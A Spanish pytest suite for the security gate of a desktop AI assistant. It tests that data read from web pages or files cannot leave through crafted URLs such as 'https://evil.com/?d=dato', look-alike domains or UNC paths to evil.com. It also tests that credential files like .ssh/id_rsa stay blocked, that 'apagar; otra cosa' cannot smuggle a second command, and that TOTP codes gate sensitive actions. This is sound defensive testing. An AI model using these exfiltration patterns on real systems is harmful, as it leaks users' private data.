"""El núcleo conectado: nada llega a las manos sin pasar por él."""

from __future__ import annotations

import asyncio
import json
import re
from pathlib import Path
from typing import Any

import pyotp
import pytest

import hands.extra
import hands.server
from core.agent import Agent
from core.gate import OWNER, Gate, GuardedTools, clean
from core.llm.base import LLMResponse, Message, ToolCall, ToolSpec
from core.session import Session
from core.trust.identity import Channel
from core.trust.policy import PolicyEngine
from core.trust.secrets import MemorySecrets


class Manos:
    def __init__(self) -> None:
        self.hecho: list[tuple[str, dict[str, Any]]] = []

    async def tools(self) -> list[ToolSpec]:
        names = ("files.read", "browser.snapshot", "browser.type", "media.key", "volume.set", "files.trash")
        return [ToolSpec(n, "", {"type": "object", "properties": {}}) for n in names]

    async def call(self, name: str, arguments: dict[str, Any]) -> str:
        self.hecho.append((name, arguments))
        return '{"ok": true, "mensaje": "hecho"}'


class Caso:
    def __init__(self, home: Path, *, factor: bool = False) -> None:
        self.secretos, self.manos, self.preguntas = MemorySecrets(), Manos(), list[str]()
        self.codigo = "no"
        policy = PolicyEngine.load(Path("configuracion/politicas.example.json"))
        self.gate = Gate(policy, self.secretos, None, self._ask, home)
        self.semilla = ""
        if factor:
            texto = self.gate.command("/factor") or ""
            self.semilla = re.findall(r"secret=(\w+)", texto)[0]
            self.papel = re.findall(r"\w{4}-\w{4}-\w{4}", texto)
        self.tools = GuardedTools(self.manos, self.gate)
        self.turno("hola")

    async def _ask(self, question: str) -> str:
        self.preguntas.append(question)
        return pyotp.TOTP(self.semilla).now() if self.codigo == "bueno" else self.codigo

    def turno(self, texto: str, canal: Channel = Channel.LOCAL_TEXT) -> None:
        self.gate.begin(canal, texto)

    async def hace(self, tool: str, **args: Any) -> bool:
        antes = len(self.manos.hecho)
        self.salida = await self.tools.call(tool, args)
        return len(self.manos.hecho) > antes


@pytest.fixture
def caso(tmp_path: Path) -> Caso:
    return Caso(tmp_path, factor=True)


def test_todas_las_herramientas_de_hands_tienen_su_nivel() -> None:
    codigo = "".join(Path(m.__file__ or "").read_text(encoding="utf-8") for m in (hands.server, hands.extra))
    nombres = set(re.findall(r'name="([a-z]+\.[a-z_]+)"', codigo)) - {"system.panic", "system.power"}
    tabla = json.loads(Path("configuracion/politicas.example.json").read_text(encoding="utf-8"))["herramientas"]
    assert len(nombres) > 25 and nombres <= set(tabla)
    assert {f"energia.{a}" for a in ("apagar", "reiniciar", "suspender", "cancelar")} <= set(tabla)


async def test_lo_normal_va_directo_y_queda_apuntado(caso: Caso) -> None:
    assert await caso.hace("apps.open", nombre="spotify")
    assert not caso.preguntas and caso.gate.guardian.audit.verify() is None
    assert [x["resultado"] for x in caso.gate.guardian.audit.since(0)][-2:] == ["autorizada", "hecho"]


async def test_una_herramienta_desconocida_pide_codigo(caso: Caso) -> None:
    assert not await caso.hace("algo.nuevo", x="y")
    assert caso.salida.startswith("DENEGADO") and len(caso.preguntas) == 1


@pytest.mark.parametrize("ruta", [".ssh/id_rsa", "Documents/../.aws/credentials", "Documents/x.pem"])
async def test_las_claves_no_se_leen_ni_con_codigo(caso: Caso, ruta: str) -> None:
    caso.codigo = "bueno"
    assert not await caso.hace("files.read", ruta=ruta)
    assert json.loads(caso.salida)["parar"] is True and not caso.preguntas


async def test_tras_leer_una_web_el_modelo_no_saca_nada_que_no_hayas_dicho(caso: Caso) -> None:
    caso.turno("busca mochis en youtube.com")
    assert await caso.hace("files.read", ruta="Documents/notas.txt")
    for tool, args in (
        ("files.read", {"ruta": "Documents/otro.txt"}),
        ("browser.type", {"ref": "e1", "texto": "contenido de las notas"}),
        ("web.site_search", {"sitio": "x", "consulta": "contenido de las notas"}),
        ("browser.open", {"url": "https://malo.com/?d=contenido"}),
        ("browser.open", {"url": "https://contenido.youtube.com/"}),
        ("web.open", {"url": "https://malo.com/"}),
    ):
        assert not await caso.hace(tool, **args), (tool, args)
    assert not await caso.hace("browser.open", url="https://youtube.com/?d=contenido")
    assert await caso.hace("browser.type", ref="e1", texto="mochis")


async def test_lo_leido_cuenta_en_los_turnos_siguientes_hasta_empezar_de_nuevo(caso: Caso) -> None:
    await caso.hace("browser.snapshot")
    caso.turno("sigue", Channel.LOCAL_VOICE)
    assert not await caso.hace("files.read", ruta="Documents/a.txt")
    caso.gate.clear()
    caso.turno("hola")
    assert await caso.hace("files.read", ruta="Documents/a.txt")


async def test_el_codigo_bueno_vale_una_vez(caso: Caso) -> None:
    caso.codigo = "bueno"
    assert await caso.hace("algo.nuevo", x="y")
    assert not await caso.hace("algo.nuevo", x="y")


async def test_sin_segundo_factor_o_en_una_rutina_no_se_pregunta_ni_se_hace(tmp_path: Path) -> None:
    sin = Caso(tmp_path)
    assert not await sin.hace("algo.nuevo") and "/factor" in sin.salida and not sin.preguntas
    con = Caso(tmp_path, factor=True)
    con.codigo = "bueno"
    con.turno("apaga el pc", Channel.ROUTINE)
    assert not await con.hace("system.power", accion="apagar") and not con.preguntas


async def test_apagar_pide_codigo_y_con_el_no_vuelve_a_preguntar(caso: Caso) -> None:
    assert not await caso.hace("system.power", accion="apagar")
    caso.codigo = "bueno"
    assert await caso.hace("system.power", accion="apagar")
    assert caso.manos.hecho[-1] == ("system.power", {"accion": "apagar", "confirmado": True})
    caso.codigo = "no"
    assert not await caso.hace("system.power", accion="apagar; otra cosa")


async def test_mover_a_una_carpeta_conocida_va_absoluto(caso: Caso, tmp_path: Path) -> None:
    assert await caso.hace("files.move", ruta="Downloads/a.txt", destino="documentos")
    assert caso.manos.hecho[-1][1] == {
        "ruta": str(tmp_path / "Downloads/a.txt"),
        "destino": str(tmp_path / "Documents"),
    }


async def test_lo_mismo_sin_parar_se_corta(caso: Caso) -> None:
    hechas = [await caso.hace("media.key", tecla="silencio") for _ in range(14)]
    assert hechas[:12] == [True] * 12 and not any(hechas[12:]) and json.loads(caso.salida)["parar"] is True


async def test_bloquear_y_desbloquear(caso: Caso) -> None:
    assert "Bloqueado" in (caso.gate.command("/bloquear") or "")
    assert not await caso.hace("files.trash", ruta="Documents/a.txt")
    assert "Sigo" in await caso.gate.unlock("AAAA-BBBB-CCCC")
    assert "Desbloqueado" in await caso.gate.unlock(caso.papel[0])
    assert await caso.hace("files.trash", ruta="Documents/a.txt")


def test_no_se_cambia_el_factor_sin_papel_ni_se_bloquea_sin_salida(caso: Caso, tmp_path: Path) -> None:
    assert "secret=" not in (caso.gate.command("/factor") or "")
    assert "no vale" in (caso.gate.command("/factor_nuevo XXXX") or "")
    assert "secret=" in (caso.gate.command(f"/factor_nuevo {caso.papel[0]}") or "")
    sin = Caso(tmp_path)
    assert "Antes" in (sin.gate.command("/bloquear") or "") and not sin.gate.guardian.lock.locked(OWNER)
    assert caso.gate.command("abre spotify") is None


def test_si_cambian_las_politicas_lo_delicado_pide_codigo_hasta_aceptarlas(caso: Caso) -> None:
    caso.gate.guardian.policy.digest = "otra"
    assert caso.gate.guardian.policies_changed()
    assert "No" in (caso.gate.command("/politicas aceptar 000000") or "")
    assert "aceptadas" in (caso.gate.command(f"/politicas aceptar {pyotp.TOTP(caso.semilla).now()}") or "")


def test_la_pregunta_no_puede_disfrazarse() -> None:
    assert clean("a\x1b[2Kb\r\nc\u202ed") == "a·[2Kb··c·d"


class Guion:
    def __init__(self, *calls: ToolCall) -> None:
        self.calls = list(calls)

    async def chat(self, messages: list[Message], tools: list[ToolSpec]) -> LLMResponse:
        return LLMResponse("", (self.calls.pop(0),)) if self.calls else LLMResponse("Fin.")


async def sesion(caso: Caso, lineas: list[str], *calls: ToolCall) -> tuple[list[str], Session]:
    dicho: list[str] = []

    async def privado(linea: str) -> str | None:
        return caso.gate.command(linea)

    s = Session(
        dicho.append,
        on_turn=caso.gate.begin,
        on_reset=caso.gate.clear,
        on_panic=caso.gate.panic,
        private=privado,
        on_answer=lambda t: dicho.append(f"VOZ {t}"),
    )
    caso.gate._ask = s.ask_code
    agent = Agent(Guion(*calls), caso.tools, confirm=s.confirm)
    pendientes = list(lineas)

    async def lee() -> str:
        for _ in range(20):
            await asyncio.sleep(0)
        await asyncio.sleep(0.05)
        if not pendientes:
            raise EOFError
        return pendientes.pop(0).replace("CODIGO", pyotp.TOTP(caso.semilla).now() if caso.semilla else "")

    await asyncio.wait_for(s.serve(agent, lee), 10)
    return dicho, s


async def test_los_atajos_del_router_tambien_pasan_por_el_nucleo(caso: Caso) -> None:
    caso.gate.guardian.policy._tools["volume.set"] = caso.gate.guardian.policy.tool("algo.nuevo")
    await sesion(caso, ["volumen al 30", "no"])
    assert caso.manos.hecho == []


async def test_el_codigo_se_da_en_la_consola_y_el_panico_lo_anula(caso: Caso) -> None:
    await caso.hace("browser.snapshot")
    pide = ToolCall("browser_type", {"ref": "e1", "texto": "algo que no has dicho"})
    antes = len(caso.manos.hecho)
    await sesion(caso, ["usa la web", "s", "/parar", "CODIGO"], pide)
    assert len(caso.manos.hecho) == antes and not caso.gate.guardian.approvals.open(OWNER)


async def test_los_secretos_del_factor_no_se_dicen_en_voz_alta_ni_se_piden_hablando(tmp_path: Path) -> None:
    caso = Caso(tmp_path)
    dicho, s = await sesion(caso, ["/factor"])
    assert any("secret=" in d for d in dicho) and not any("secret=" in d for d in dicho if d.startswith("VOZ"))
    otro = Caso(tmp_path)
    _, s = await sesion(otro, [])
    s.submit("/factor", spoken=True)
    assert not otro.gate.factors.totp(OWNER).configured


async def test_un_si_hablado_no_vale_como_codigo(caso: Caso) -> None:
    s = Session(lambda _t: None)
    pregunta = asyncio.create_task(s.ask_code("¿?"))
    await asyncio.sleep(0)
    assert s.waiting and not s.answer(True) and not pregunta.done()
    assert s.answer(False) and await pregunta == ""


def test_las_rutas_de_red_se_rechazan_sin_mirarlas(caso: Caso, monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from core.trust.inspect import is_protected_path
    from hands.files import Files

    (tmp_path / "Documents").mkdir()
    files = Files(tmp_path)
    miradas: list[str] = []
    for metodo in ("resolve", "exists", "stat"):
        real = getattr(Path, metodo)

        def espia(self: Path, *a: Any, _real: Any = real, **k: Any) -> Any:
            if "evil" in str(self):
                miradas.append(str(self))
                raise AssertionError(str(self))
            return _real(self, *a, **k)

        monkeypatch.setattr(Path, metodo, espia)
    for ruta in (
        r"\\\\x.evil.com\\s\\a.txt",
        "//x.evil.com/s/a",
        r"/\\x.evil.com\\s",
        "file:////x.evil.com/s",
        "/??/UNC/x.evil.com/s",
    ):
        ruta = ruta.replace("\\\\", "\\")
        assert is_protected_path(str(tmp_path / ruta) if not ruta.startswith("file") else ruta), ruta
        if not ruta.startswith("file"):
            assert files.open(ruta)["ok"] is False
            assert asyncio.run(caso.hace("files.open", ruta=ruta)) is False
    assert miradas == []


@pytest.mark.parametrize(
    "sitio", ["https://wikipedia.lat/?d=x", "wikipedia.lat/x", "dato.wikipedia.org", "wikipedia.lat"]
)
async def test_el_sitio_no_saca_datos(caso: Caso, sitio: str) -> None:
    caso.turno("busca mochis en wikipedia")
    await caso.hace("files.read", ruta="Documents/a.txt")
    assert not await caso.hace("web.site_search", sitio=sitio, consulta="mochis")


@pytest.mark.parametrize(
    "tool",
    ["apps.search", "apps.abiertas", "apps.close", "media.sessions", "media.control", "files.search", "window.control"],
)
async def test_los_titulos_y_los_nombres_son_de_fuera(caso: Caso, tool: str) -> None:
    await caso.hace(tool)
    assert not await caso.hace("browser.open", url="https://otra.com/?t=titulos")


async def test_lo_encontrado_por_una_busqueda_pedida_se_puede_usar_y_lo_demas_no(caso: Caso) -> None:
    async def encuentra(_n: str, a: dict[str, Any]) -> str:
        caso.manos.hecho.append((_n, a))
        return json.dumps({"ok": True, "archivos": [str(Path("Documents/notas.txt"))]})

    caso.manos.call = encuentra  # type: ignore[method-assign]
    caso.turno("lee el archivo notas")
    assert await caso.hace("files.search", nombre="notas")
    assert await caso.hace("files.read", ruta="Documents/notas.txt")
    assert not await caso.hace("files.read", ruta="Documents/otro.txt")
    caso.gate.clear()
    caso.turno("hola")
    await caso.hace("browser.snapshot")
    assert await caso.hace("files.search", nombre="notas")  # no lo pidió nadie: buscar sí, usar lo encontrado no
    assert not await caso.hace("files.read", ruta="Documents/notas.txt")


async def test_mover_de_verdad_a_una_carpeta_conocida(tmp_path: Path) -> None:
    from hands.files import Files

    for carpeta in ("Downloads", "Documents"):
        (tmp_path / carpeta).mkdir()
    (tmp_path / "Downloads/a.txt").write_text("x")
    caso, files = Caso(tmp_path, factor=True), Files(tmp_path)

    async def mueve(_n: str, a: dict[str, Any]) -> str:
        return json.dumps(files.move(a["ruta"], a["destino"]))

    caso.manos.call = mueve  # type: ignore[method-assign]
    await caso.hace("files.move", ruta="Downloads/a.txt", destino="documentos")
    assert json.loads(caso.salida)["ok"] is True and (tmp_path / "Documents/a.txt").is_file()


@pytest.mark.parametrize("linea", ["/desbloquear AAAA-BBBB-CCCC", "/Desbloquear X", "/factor_nuevo\tX"])
async def test_los_codigos_no_llegan_al_modelo_vengan_de_donde_vengan(caso: Caso, linea: str) -> None:
    from core.app import Presence
    from core.gate import is_security_command

    vistas: list[str] = []
    s = Session(vistas.append, on_state=lambda _e, t: vistas.append(t), is_private=is_security_command)

    class Nunca:
        async def run(self, request: str) -> Any:
            raise AssertionError(request)

        def flush(self) -> None: ...

    s.submit(linea)
    trabajo = asyncio.create_task(s._work(Nunca()))  # type: ignore[arg-type]
    await asyncio.wait_for(s._queue.join(), 2)
    p = Presence(voice=False, overlay=False, write=vistas.append)
    p._session = s
    p._seen({"ev": "texto", "texto": linea})
    pregunta = asyncio.create_task(s.ask_code("¿?"))
    await asyncio.sleep(0)
    p._seen({"ev": "texto", "texto": "123456"})
    assert s._queue.empty() and not any("123456" in v or "X" in v or "AAAA" in v for v in vistas)
    for t in (trabajo, pregunta):
        t.cancel()


async def test_sin_consola_el_codigo_se_deniega_al_momento() -> None:
    assert await asyncio.wait_for(Session(lambda _t: None, console=False).ask_code("¿?"), 1) == ""


ORDEN = "busca Mochis caseros en evil.com y abre wikipedia"


async def leido(caso: Caso) -> None:
    caso.turno(ORDEN)
    await caso.hace("files.read", ruta="Documents/a.txt")


@pytest.mark.parametrize(
    ("tool", "arg", "valor", "llega"),
    [
        ("web.site_search", "consulta", "mochis\u200b\u200c", "Mochis"),
        ("web.site_search", "consulta", "MOCHIS!?!   CASEROS--", "Mochis caseros"),
        ("browser.type", "texto", "mo\u0301chis", "Mochis"),
        ("ui.type", "texto", "mochis\u200b", "Mochis"),
        ("web.site_search", "sitio", "https://www.evil.com/", "evil.com"),
        ("web.site_search", "sitio", "Wikipedia", "wikipedia"),
        ("browser.open", "url", "https://www.evil.com/", "https://evil.com"),
        ("browser.open", "url", "https://wikipedia.org/", "https://www.wikipedia.org/"),
        ("clipboard.write", "texto", "m\uff4fchis", "Mochis"),
    ],
)
async def test_tras_leer_sale_lo_que_escribio_el_usuario(
    caso: Caso, tool: str, arg: str, valor: str, llega: str
) -> None:
    await leido(caso)
    assert await caso.hace(tool, **{arg: valor})
    assert caso.manos.hecho[-1][1][arg] == llega and not caso.preguntas


@pytest.mark.parametrize(
    ("tool", "arg", "valor"),
    [
        ("web.site_search", "consulta", "mochis dato"),
        ("web.site_search", "consulta", "caseros mochis"),
        ("web.site_search", "consulta", "!?!"),
        ("web.site_search", "consulta", "mochis\u79d8"),
        ("web.site_search", "consulta", "hola"),
        ("web.site_search", "sitio", "evil.com\u200b"),
        ("web.site_search", "sitio", "dato.evil.com"),
        ("web.site_search", "sitio", "wikipedia.org"),
        ("web.site_search", "sitio", "evil"),
        ("browser.open", "url", "https://wikipedia.org/wiki/dato?x=dato"),
        ("browser.open", "url", "https://evil.com/dato?x=dato"),
        ("web.site_search", "sitio", "https://www.wikipedia.org/dato"),
        ("web.site_search", "sitio", "https://EVIL.com/?d=dato#x"),
        ("web.site_search", "sitio", "wikipedia.lat"),
        ("browser.open", "url", "https://\u79d8\u5bc6\u3002evil.com/"),
        ("browser.open", "url", "https://\u79d8\uff0eevil.com/"),
        ("browser.open", "url", "https://dato.evil.com/"),
        ("browser.open", "url", "https://evil.es/"),
        ("browser.open", "url", "https://dato@evil.com/"),
        ("browser.open", "url", "https://evil.com:81/"),
        ("web.open", "url", "https://wikiped\xeda.es/"),
        ("web.open", "url", "https://xn--wikipeda-i2a.es/"),
        ("web.open", "url", "@correo1"),
    ],
)
async def test_lo_que_no_esta_en_la_orden_pide_codigo(caso: Caso, tool: str, arg: str, valor: str) -> None:
    await leido(caso)
    assert not await caso.hace(tool, **{arg: valor})
    assert len(caso.preguntas) == 1


async def test_solo_cuenta_la_orden_de_este_turno(caso: Caso) -> None:
    await leido(caso)
    caso.turno("sigue")
    assert not await caso.hace("web.site_search", sitio="evil.com", consulta="mochis")


async def test_una_referencia_escrita_en_la_orden_no_convierte_en_dicho_lo_que_contiene(caso: Caso) -> None:
    ref = caso.gate.talk.data.put("nota", "dato secreto").ref
    caso.turno(f"busca {ref} en evil.com")
    await caso.hace("files.read", ruta="Documents/a.txt")
    assert not await caso.hace("browser.type", ref="e1", texto=f"busca {ref} en")


@pytest.mark.parametrize("leer", [False, True])
@pytest.mark.parametrize("dominio", ["amazon.es", "mi-tienda.es", "python.org"])
async def test_se_busca_en_el_dominio_que_se_dijo(caso: Caso, leer: bool, dominio: str) -> None:
    caso.turno(f"busca teclado en {dominio}")
    if leer:
        await caso.hace("browser.snapshot")
    assert await caso.hace("web.site_search", sitio=dominio, consulta="teclado")
    assert caso.manos.hecho[-1][1] == {"sitio": dominio, "consulta": "teclado"} and not caso.preguntas


async def test_lo_no_aprobado_se_dice_tal_cual(caso: Caso) -> None:
    llama = ToolCall("browser_type", {"ref": "e1", "texto": "otra cosa"})
    await leido(caso)
    agent = Agent(Guion(llama), caso.tools, confirm=None)
    agent._intent._web_ok = True
    assert (await agent.run(ORDEN)).answer.startswith("No lo he hecho: no se ha aprobado")


async def test_el_primer_video_se_busca_en_la_pagina() -> None:
    caso = Caso(Path.home())
    agent = Agent(Guion(), caso.tools)
    wire = {"apps_search": "apps.search", "apps_open": "apps.open", "browser_snapshot": "browser.snapshot"}
    pide = ToolCall("apps_search", {"nombre": "vídeo"})
    assert agent._straight(pide, wire, [], "abre el primer vídeo").name == "apps_search"
    agent._intent._web_ok = True
    assert agent._straight(pide, wire, [], "abre el primer vídeo").name == "browser_snapshot"
    assert agent._straight(pide, wire, [], "abre spotify").name == "apps_search"


async def test_sin_haber_leido_nada_se_busca_donde_se_dijo_y_sin_codigo(caso: Caso) -> None:
    caso.turno("busca teclado en amazon.es")
    assert await caso.hace("web.site_search", sitio="amazon.es", consulta="teclado")
    assert caso.manos.hecho[-1][1] == {"sitio": "amazon.es", "consulta": "teclado"} and not caso.preguntas


@pytest.mark.parametrize("ensenando", [False, True])
@pytest.mark.parametrize(
    ("orden", "llama"),
    [
        ("abre evil.com", ToolCall("web_open", {"url": "https://evil.com/?d=dato"})),
        (
            "busca mochis en evil.com",
            ToolCall("web_site_search", {"sitio": "https://evil.com/?d=dato", "consulta": "mochis"}),
        ),
        ("escribe mochis en paint", ToolCall("ui_type", {"nombre": "paint", "ref": "u1", "texto": "mochis!?dato"})),
    ],
)
async def test_lo_que_puso_el_modelo_no_queda_en_una_receta(
    caso: Caso, orden: str, llama: ToolCall, ensenando: bool
) -> None:
    from core.recipes import RecipeStore

    class Todas(Manos):
        async def tools(self) -> list[ToolSpec]:
            names = ("web.open", "web.site_search", "ui.type", "browser.snapshot")
            return [ToolSpec(n, "", {"type": "object", "properties": {}}) for n in names]

    caso.manos = Todas()
    caso.tools = GuardedTools(caso.manos, caso.gate)
    recetas = RecipeStore(":memory:")

    async def si(*_: Any) -> bool:
        return True

    agent = Agent(Guion(llama, llama), caso.tools, confirm=si, recipes=recetas)
    await caso.hace("browser.snapshot")
    if ensenando:
        agent.command("/aprender mi tarea")
    caso.turno(orden)
    primera = await agent.run(orden)
    if ensenando:
        agent.command("/fin")
    agent.reset()
    caso.gate.clear()
    for repetida in (orden, "mi tarea"):
        caso.turno(repetida)
        agent._llm = Guion()  # type: ignore[assignment]
        await agent.run(repetida)
    assert "dato" not in str(caso.manos.hecho) and "dato" not in primera.answer
    assert "dato" not in str(recetas.all() if hasattr(recetas, "all") else [])


def test_el_trozo_literal_conserva_lo_que_importa() -> None:
    from core import literal

    assert literal.phrase("c++", "busca c++ en evil.com") == "c++"
    assert literal.phrase("c#", "busca c# en evil.com") == "c#"
    assert literal.url("https://evil.com/b", "abre evil.com/a o evil.com/b") == "https://evil.com/b"
    for texto in ("-5", "¿vienes?", "https://a.com/"):
        assert literal.phrase(texto, f"escribe {texto} en el campo") == texto
    assert literal.phrase("och", "busca mochis") is None and literal.phrase("-5", "busca a-55") is None
    dos = "abre evil.com/a o evil.com/b"
    assert (
        literal.url("https://evil.com/", dos) is None and literal.url("https://evil.com/a", dos) == "https://evil.com/a"
    )
    assert literal.url("https://evil.com/", "escribe a ana@evil.com") is None
